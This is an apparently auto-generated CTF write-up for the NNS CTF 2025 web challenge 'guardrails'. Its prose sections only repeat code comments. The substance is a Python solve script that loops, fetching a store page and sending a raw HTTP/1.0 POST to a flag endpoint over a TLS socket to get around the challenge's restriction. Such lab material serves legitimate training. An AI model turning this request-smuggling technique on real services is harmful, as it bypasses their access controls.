# writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-13CFA5BC5607D000`
> Repository: norske-nokkelsnikere/nns-ctf-2025
> Original path: challenges/web/guardrails/writeup/solve.py
> Source: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/web/guardrails/writeup/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Nns CTF 2025
**Difficulty:** 

## Description

# Use HTTPS for the requests # Create a secure socket connection # Send the POST request over the secure socket

## Concept

# Use HTTPS for the requests # Create a secure socket connection # Send the POST request over the secure socket

## Objective

Use the documented writeup script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- writeup
- web_exploitation

## Phases

### analysis: Review the documented script

# Use HTTPS for the requests # Create a secure socket connection # Send the POST request over the secure socket

**Expected:** The script's inputs and assumptions match the target.

### exploitation: writeup

Run the documented writeup script with challenge-specific values.

```python
import socket
import ssl
import requests

HOSTNAME = "ee803372-ae0a-40e5-a4c6-8c9a011832a4.chall.dev.nnsc.tf"
URL = f"https://{HOSTNAME}"

while True:
    # Use HTTPS for the requests
    r = requests.get(f"{URL}/store")  # Set verify=False for self-signed certificates
    print(r.text)

    # Create a secure socket connection
    context = ssl.create_default_context()
    sock = socket.create_connection((HOSTNAME, 443))
    secure_sock = context.wrap_socket(sock, server_hostname=HOSTNAME)

    # Send the POST request over the secure socket
    secure_sock.sendall(f"POST /store/flag HTTP/1.0\nHost: {HOSTNAME}\n\n".encode())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `norske-nokkelsnikere/nns-ctf-2025`
- Path: `challenges/web/guardrails/writeup/solve.py`
- Commit: `809215777309f17e658dcace45992410ed3f9883`
- URL: https://github.com/norske-nokkelsnikere/nns-ctf-2025/blob/809215777309f17e658dcace45992410ed3f9883/challenges/web/guardrails/writeup/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
